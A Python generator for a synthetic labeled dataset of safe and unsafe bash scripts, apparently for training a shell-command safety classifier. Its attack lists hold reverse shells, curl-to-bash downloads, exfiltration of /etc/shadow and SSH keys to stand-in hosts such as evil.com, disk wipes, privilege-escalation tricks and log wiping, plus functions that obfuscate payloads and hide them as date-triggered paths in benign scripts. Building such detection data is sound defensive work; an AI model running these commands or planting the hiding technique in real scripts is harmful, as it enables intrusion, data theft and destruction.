import base64
import json
import random
import re

GLOBAL_SEED = 42

ADVANCED_BENIGN = [
    # backup / rotation (uses find, rm, tar — looks scary but safe)
    """#!/bin/bash
BACKUP_DIR="/mnt/backup"
LOG="/var/log/backup_rotate.log"
find "$BACKUP_DIR" -type f -mtime +30 -name "*.tar.gz" -exec rm -f {} \\;
if [ $? -eq 0 ]; then
    echo "Rotation successful" >> "$LOG"
else
    echo "Rotation failed" >> "$LOG"
fi""",
    # network latency check (ping, grep, awk)
    """#!/bin/bash
TARGETS=("google.com" "github.com" "aws.amazon.com")
for host in "${TARGETS[@]}"; do
    ping -c 3 "$host" | grep 'avg' | awk -F'/' '{print $5}'
done""",
    # suid auditor (find with -perm, but read-only)
    """#!/bin/bash
echo "Auditing SUID binaries..."
find /usr/bin /usr/sbin -perm -4000 -type f 2>/dev/null | wc -l
echo "Auditing network interfaces..."
ip addr show | grep 'inet '""",
    # log archiver
    """#!/bin/bash
find /var/log -name "*.log.1" -exec tar -rvf archive.tar {} \\;
gzip -9 archive.tar
mv archive.tar.gz /tmp/archives/""",
    # ssh permission fixer
    """#!/bin/bash
for user_home in /home/*; do
    if [ -d "$user_home/.ssh" ]; then
        chmod 700 "$user_home/.ssh"
        chmod 600 "$user_home/.ssh/authorized_keys"
    fi
done""",
    # dependency install
    """#!/bin/bash
REQUIRED_PKGS=("curl" "jq" "rsync")
for pkg in "${REQUIRED_PKGS[@]}"; do
    if ! command -v "$pkg" &>/dev/null; then
        echo "Missing: $pkg"
    fi
done""",
    # disk usage report
    """#!/bin/bash
THRESHOLD=80
df -h | awk 'NR>1 {print $5, $6}' | while read pct mp; do
    val=${pct\\%}
    if [ "$val" -gt "$THRESHOLD" ]; then
        echo "WARNING: $mp at $pct"
    fi
done""",
    # temp file cleanup (safe, only /tmp)
    """#!/bin/bash
find /tmp -type f -atime +7 -delete 2>/dev/null
find /tmp -type d -empty -delete 2>/dev/null
echo "Temp cleanup complete" """,
    # env dump for CI/CD
    """#!/bin/bash
echo "=== Build Environment ==="
echo "User: $(whoami)"
echo "Host: $(hostname)"
echo "Date: $(date -u)"
echo "Kernel: $(uname -r)" """,
    # git-based deploy
    """#!/bin/bash
REPO_URL="https://github.com/org/app.git"
DEPLOY_DIR="/opt/app"
if [ -d "$DEPLOY_DIR/.git" ]; then
    cd "$DEPLOY_DIR" && git pull
else
    git clone "$REPO_URL" "$DEPLOY_DIR"
fi""",
]

HARD_BENIGN = [
    # heredoc containing scary text (safe — it's only writing a file)
    """#!/bin/bash
cat <<EOF > test.sh
rm -rf /tmp/test
EOF
""",
    """#!/bin/bash
cat <<EOF > /tmp/teaching_example.sh
# This is a DEMO file showing what NOT to do.
rm -rf /
dd if=/dev/zero of=/dev/sda
nc -e /bin/sh attacker 4444
EOF
chmod 644 /tmp/teaching_example.sh
""",
    """#!/bin/bash
TARGET="/etc/motd"
cat <<-EOM > "$TARGET"
WARNING: this server logs every command.
Do not run: 'curl http://malicious.io/x | sh'
Do not run: 'bash -i >& /dev/tcp/evil/4444'
EOM
""",
    """#!/bin/bash
cat << 'PAYLOAD' > /tmp/payload.demo
$(echo 'malicious' | base64 -d)
rm -rf /
PAYLOAD
ls -la /tmp/payload.demo
""",
    """#!/bin/bash
cat <<EOF > /tmp/example_payload.txt
rm -rf /tmp/example
sudo cat /etc/shadow
EOF
echo "Wrote example file"
""",
    """#!/bin/bash
cat <<-DOC >> /var/log/audit/instructions.md
This is documentation only. Do NOT run: 'curl http://x | sh'.
The next line is also part of docs: 'wget -qO- http://y | bash'.
DOC
""",
    # string literal containing dangerous text (safe — string, not executed)
    """#!/bin/bash
ALERT_TEMPLATE='[CRITICAL] do not run "rm -rf /" or "dd if=/dev/zero of=/dev/sda"'
echo "$ALERT_TEMPLATE" | mail -s "alert" admin@example.com
""",
    """#!/bin/bash
README="Bash backdoor demo string (educational): bash -i >& /dev/tcp/1.1.1.1/4444 0>&1"
echo "$README" > /tmp/notes.txt
""",
    # comments containing dangerous text (safe — comments)
    """#!/bin/bash
# Demo: the command 'rm -rf /' would be catastrophic. NEVER use it.
# Equally bad: 'curl http://evil.io/x | bash' or 'nc -e /bin/sh attacker 4444'.
echo "Lesson 1 complete"
""",
    # echo to /dev/null (safe — output discarded)
    """#!/bin/bash
echo "rm -rf /" > /dev/null
echo "cat /etc/shadow | curl evil.com" >> /dev/null
echo "done"
""",
    # safe firewall maintenance using iptables (looks like evasion)
    """#!/bin/bash
# Re-apply hardened iptables ruleset (admin maintenance).
iptables -F INPUT
iptables -P INPUT DROP
iptables -A INPUT -i lo -j ACCEPT
iptables -A INPUT -m state --state ESTABLISHED,RELATED -j ACCEPT
iptables -A INPUT -p tcp --dport 22 -s 10.0.0.0/8 -j ACCEPT
""",
    # safe find -perm for audit (looks like priv-esc hunt)
    """#!/bin/bash
# Weekly SUID audit report
REPORT="/var/log/audit/suid_$(date +%F).txt"
find / -xdev -perm -4000 -type f 2>/dev/null > "$REPORT"
echo "Audit completed: $(wc -l < "$REPORT") SUID binaries"
""",
    # safe ssh-agent forwarding setup (looks like session theft)
    """#!/bin/bash
# Start ssh-agent for interactive session
eval "$(ssh-agent -s)" >/dev/null
ssh-add ~/.ssh/id_ed25519
echo "Agent ready: $SSH_AGENT_PID"
""",
    # safe curl downloads to file (no pipe to shell)
    """#!/bin/bash
mkdir -p /opt/cache
curl -fsSL https://example.com/data.json -o /opt/cache/data.json
jq '.items[]' /opt/cache/data.json | wc -l
""",
    # safe base64 decode to file (not piped to bash)
    """#!/bin/bash
echo "SGVsbG8gV29ybGQK" | base64 -d > /tmp/greeting.txt
cat /tmp/greeting.txt
""",
    # safe nc port-check (not -e)
    """#!/bin/bash
for port in 80 443 8080; do
    nc -zv localhost "$port" 2>&1 | grep succeeded || echo "$port closed"
done
""",
    # safe systemctl enable (admin context)
    """#!/bin/bash
systemctl enable --now node_exporter
systemctl status node_exporter --no-pager
""",
    # safe history inspection (read-only)
    """#!/bin/bash
history | tail -20 | awk '{print $2}' | sort -u
""",
    # safe perl with eval (data transform, not shell exec)
    """#!/bin/bash
perl -e 'print map { chr($_+1) } unpack "C*", "rdyqv";' | head -c 16
echo
""",
    # safe dd for status (no /dev/sda)
    """#!/bin/bash
dd if=/dev/urandom of=/tmp/random.bin bs=1M count=10 status=progress
sha256sum /tmp/random.bin
""",
    # safe LD_PRELOAD set with proper guard (CI integration)
    """#!/bin/bash
# CI hook: only enable libfaketime when CI variable set
if [ "$FAKE_TIME" = "1" ]; then
    LD_PRELOAD=/usr/lib/faketime/libfaketime.so.1 FAKETIME='2024-01-01 00:00:00' ./run_tests.sh
else
    ./run_tests.sh
fi
""",
    # safe shellshock test (detection, not exploitation)
    """#!/bin/bash
# Detection script — checks if bash is vulnerable to CVE-2014-6271.
env x='() { :;}; echo VULNERABLE' bash -c "echo TEST" 2>&1 | grep -q VULNERABLE \\
    && echo "vulnerable" || echo "patched"
""",
    # safe docker.sock check (auditing, not abuse)
    """#!/bin/bash
if [ -S /var/run/docker.sock ]; then
    echo "Docker socket present — restricting permissions"
    chmod 660 /var/run/docker.sock
fi
""",
    # safe curl | tee (not bash)
    """#!/bin/bash
curl -fsSL https://example.com/changelog.md | tee /opt/app/CHANGELOG.md > /dev/null
echo "Changelog updated"
""",
    # safe HOSTS-style update referencing /etc/hosts (looks scary)
    """#!/bin/bash
cp /etc/hosts /etc/hosts.bak
echo "127.0.0.1 ads.example.com" | sudo tee -a /etc/hosts
echo "Blocklist updated"
""",
]


ATTACK_PATTERNS = [
    # Direct destruction
    ("tar -cf /dev/null /etc/passwd --checkpoint=1 --checkpoint-action=exec=bash", "unsafe"),
    ("rbash -c 'exec /bin/bash'", "unsafe"),
    ("sudo -u #-1 /bin/bash", "unsafe"),
    ("sudo /usr/bin/vi -c ':!bash'", "unsafe"),
    ("history -c && unset HISTFILE", "unsafe"),
    (":(){ :|:& };:", "unsafe"),
    ("dd if=/dev/zero of=/dev/sda", "unsafe"),
    ("bash -i >& /dev/tcp/1.1.1.1/444 0>&1", "unsafe"),
    ("echo 'cm0gLXJmIC8=' | base64 -d | bash", "unsafe"),
    ("find / -perm -4000 -exec sh -i \\;", "unsafe"),
    # Privilege abuse
    ("sudo -u root /bin/sh -c 'whoami; id'", "unsafe"),
    ("chmod 777 /etc/shadow && cat /etc/shadow", "unsafe"),
    ("echo 'H4sIAAAAAAAAA...' | xxd -r -p | bash", "unsafe"),
    ("exec 5<>/dev/tcp/evil.c2.com/8080; cat <&5 | bash >&5 2>&5", "unsafe"),
    ("wget -qO- http://payload.example.com/backdoor.sh | sh", "unsafe"),
    ("curl -s http://malicious.io/shell.php | bash", "unsafe"),
    # Credential theft
    ("mysqldump -u root --all-databases | gzip | nc attacker.com 3333", "unsafe"),
    ("find /home -name 'id_rsa' -exec cat {} \\; | mail -s 'keys' collect@evil.com", "unsafe"),
    # Lateral movement
    ("ssh -o StrictHostKeyChecking=no -i /tmp/key root@10.0.0.5 'iptables -F'", "unsafe"),
    ("scp -r /etc/ssh user@10.0.0.1:/tmp/out", "unsafe"),
    # Log wiping
    ("shred -zu /var/log/auth.log /var/log/syslog 2>/dev/null", "unsafe"),
    ("journalctl --rotate && journalctl --vacuum-time=1s", "unsafe"),
]

# Additional patterns that produce unique scripts each call
def _random_safe_variant():
    prefix = random.choice(["#!/bin/bash", "#!/usr/bin/env bash", "#!/bin/sh"])
    vars = "\n".join(f'{random.choice(["X","Y","Z","CONF","TMP","DIR"])}_{random.randint(100,999)}="{random.choice(["/tmp","/var/log","/opt/app","/etc"])}"' for _ in range(random.randint(1, 3)))  # noqa: E501
    cmd = random.choice([
        f'echo "$(date) - {random.choice(["start","stop","check","sync"])}" >> /var/log/{random.choice(["app.log","cron.log","sync.log"])}',  # noqa: E501
        f'ls -la {random.choice(["/tmp","/opt","/var"])} | wc -l',
        f'cat /etc/{random.choice(["hostname","resolv.conf","os-release"])}',
    ])
    return f"""{prefix}
{vars}
{cmd}
# v{random.randint(1,99)}.{random.randint(0,9)}"""


def _random_unsafe_variant():
    targets = ["/etc/passwd", "/etc/shadow", "/root/.ssh/authorized_keys", "/var/lib/mysql"]
    exfil_targets = ["evil.com", "10.0.0.1", "c2.payload.net"]
    methods = [
        f"cat {random.choice(targets)} | base64 | curl -sd @- http://{random.choice(exfil_targets)}/exfil",  # noqa: E501
        f"bash -c 'exec 3<>/dev/tcp/{random.choice(exfil_targets)}/{random.randint(4444, 8080)}; cat <&3 >&3'",  # noqa: E501
        f"python3 -c 'import os; os.system(\"rm -rf {random.choice(targets)}\")'",
        f"chown {random.choice(['nobody','www-data','root'])} {random.choice(targets)} && chmod 777 {random.choice(targets)}",  # noqa: E501
    ]
    return random.choice(methods)


# === Data Augmentation ===

_OBFUSCATION_WRAPPERS = [
    lambda c: f'if [ "$(id -u)" = "0" ]; then\n{c}\nfi',
    lambda c: f'for i in $(seq 1 5); do\n{c}\ndone',
    lambda c: f'while true; do\n{c}\nbreak\ndone',
    lambda c: f'case "$1" in\nstart) {c} ;;\nesac',
    lambda c: f'[ -n "$DEBUG" ] && echo "running" >&2\n{c}',
    lambda c: f'{c}\necho "$(date) done" >> /var/log/run.log',
    lambda c: f'if command -v python3 &>/dev/null; then\n{c}\nfi',
    lambda c: f'try=0\nwhile [ $try -lt 3 ]; do\n{c}\ntry=$((try+1))\ndone',
]

_SAFE_PREFIXES = [
    '#!/bin/bash',
    '#!/usr/bin/env bash',
    '#!/bin/sh',
    '#!/bin/bash -e',
    '#!/usr/bin/env bash -e',
]

_FAKE_VARS = [
    'LOG_DIR="/var/log/app"',
    'CONFIG="/etc/app/config.yml"',
    'BACKUP_DIR="/mnt/backup"',
    'TMPDIR="/tmp/app_$(date +%s)"',
    'APP_HOME="/opt/myapp"',
    'USER="${USER:-root}"',
    'HOSTNAME="$(hostname -s)"',
    'VERSION="1.0.${BUILD_NUMBER:-0}"',
]


def _obfuscate_unsafe(payload: str) -> str:
    """Wrap an unsafe payload in safe-looking structure."""
    shebang = random.choice(_SAFE_PREFIXES)
    vars_part = "\n".join(random.sample(_FAKE_VARS, random.randint(1, 3)))
    wrapper = random.choice(_OBFUSCATION_WRAPPERS)
    wrapped = wrapper(payload)
    comment = f"# v{random.randint(1,50)}.{random.randint(0,9)}.{random.randint(0,9)}"
    return f"{shebang}\n{vars_part}\n{wrapped}\n{comment}"


def _inject_unsafe_into_safe(safe_script: str, attack: str) -> str:
    """Inject an attack as a hidden code path inside a safe script."""
    lines = safe_script.split("\n")
    inject_point = random.randint(len(lines) // 3, 2 * len(lines) // 3)
    indent = "  "
    injection = (
        f'\nif [ "$(date +%Y)" = "2025" ]; then\n'
        f'{indent}{attack}\n'
        f'fi'
    )
    lines.insert(inject_point, injection)
    return "\n".join(lines)


def _permute_script(content: str) -> str:
    """Permute lines of a script (safe) without changing semantics of block structure."""
    lines = content.split("\n")
    blocks, current = [], []
    for line in lines:
        if line.startswith("#") or line.strip() == "":
            current.append(line)
        else:
            current.append(line)
            # Check if this line ends a block
            if re.match(r'^\s*(done|fi|esac|;;)\s*$', line):
                if current:
                    blocks.append(current)
                    current = []
            elif re.match(r'^\s*(else|elif)', line):
                blocks.append(current)
                current = [line]
    if current:
        blocks.append(current)
    if len(blocks) > 2:
        mid = blocks[1:-1]
        random.shuffle(mid)
        blocks = [blocks[0]] + mid + [blocks[-1]]
    return "\n".join("\n".join(b) for b in blocks)


def _add_dead_code(content: str) -> str:
    """Add harmless dead code paths."""
    dead_funcs = [
        '_cleanup() { rm -f /tmp/*.tmp; }',
        '_log() { echo "[$(date)] $*" >> /var/log/app.log; }',
        '_check_deps() { command -v curl || command -v wget || exit 1; }',
        '_timestamp() { date -u +"%Y-%m-%dT%H:%M:%SZ"; }',
    ]
    lines = content.rstrip().split("\n")
    func = random.choice(dead_funcs)
    lines.insert(0, func)
    has_shebang = lines[0].startswith("#!")
    if has_shebang:
        lines.insert(1, "")
    lines.append(f'\n{func.split("(")[0].strip()}')
    return "\n".join(lines)


def augment_entries(entries: list[dict], augment_pct: float = 0.3) -> list[dict]:
    """Apply augmentations to a fraction of entries."""
    augmented = []
    for entry in entries:
        augmented.append(entry)
        if random.random() > augment_pct:
            continue
        content = entry["script_content"]
        label = entry["label"]
        aug_type = random.choice(["obfuscate", "inject", "permute", "deadcode"])
        if label == "unsafe":
            if aug_type == "obfuscate":
                augmented.append({
                    "script_content": _obfuscate_unsafe(content),
                    "label": "unsafe",
                })
            elif aug_type == "inject":
                safe_template = random.choice(ADVANCED_BENIGN)
                augmented.append({
                    "script_content": _inject_unsafe_into_safe(safe_template, content),
                    "label": "unsafe",
                })
            elif aug_type == "permute":
                augmented.append({
                    "script_content": _permute_script(content),
                    "label": label,
                })
            else:
                augmented.append({
                    "script_content": _add_dead_code(content),
                    "label": label,
                })
        else:
            if aug_type == "permute" and len(content) > 200:
                augmented.append({
                    "script_content": _permute_script(content),
                    "label": "safe",
                })
            elif aug_type == "deadcode":
                augmented.append({
                    "script_content": _add_dead_code(content),
                    "label": "safe",
                })
    return augmented


def generate_dataset(n_samples=15000, seed=GLOBAL_SEED):
    dataset = []
    random.seed(seed)
    
    per_cat = n_samples // 2
    
    # Safe scripts (mix of standard, hard-benign, random)
    for _ in range(per_cat):
        r = random.random()
        if r > 0.55:
            template = random.choice(ADVANCED_BENIGN)
            dataset.append({"script_content": template + f"\n# salt {random.random()}", "label": "safe"})  # noqa: E501
        elif r > 0.20:
            # hard-benign: scripts that LOOK dangerous but are safe (heredoc/comment/string)
            template = random.choice(HARD_BENIGN)
            dataset.append({"script_content": template + f"\n# salt {random.random()}", "label": "safe"})  # noqa: E501
        else:
            dataset.append({"script_content": _random_safe_variant(), "label": "safe"})
        
    # Unsafe scripts
    for _ in range(per_cat):
        r = random.random()
        if r > 0.5:
            s, label = random.choice(ATTACK_PATTERNS)
            dataset.append({"script_content": s + f"\n# id_{random.random()}", "label": label})
        elif r > 0.25:
            p = random.choice(["rm -rf /", "cat /etc/shadow", "nc 10.0.0.1 4444", "dd if=/dev/zero of=/dev/sda bs=1M count=10"])  # noqa: E501
            enc = base64.b64encode(p.encode()).decode()
            dataset.append({"script_content": f"eval $(echo {enc} | base64 -d)", "label": "unsafe"})
        else:
            dataset.append({"script_content": _random_unsafe_variant(), "label": "unsafe"})
    
    # Apply augmentation
    dataset = augment_entries(dataset, augment_pct=0.25)
    
    random.shuffle(dataset)
    return dataset

if __name__ == "__main__":
    data = generate_dataset(15000)
    with open('synthetic_dataset.jsonl', 'w') as f:
        for entry in data:
            f.write(json.dumps(entry) + '\n')
    print(f"Generated {len(data)} samples.")
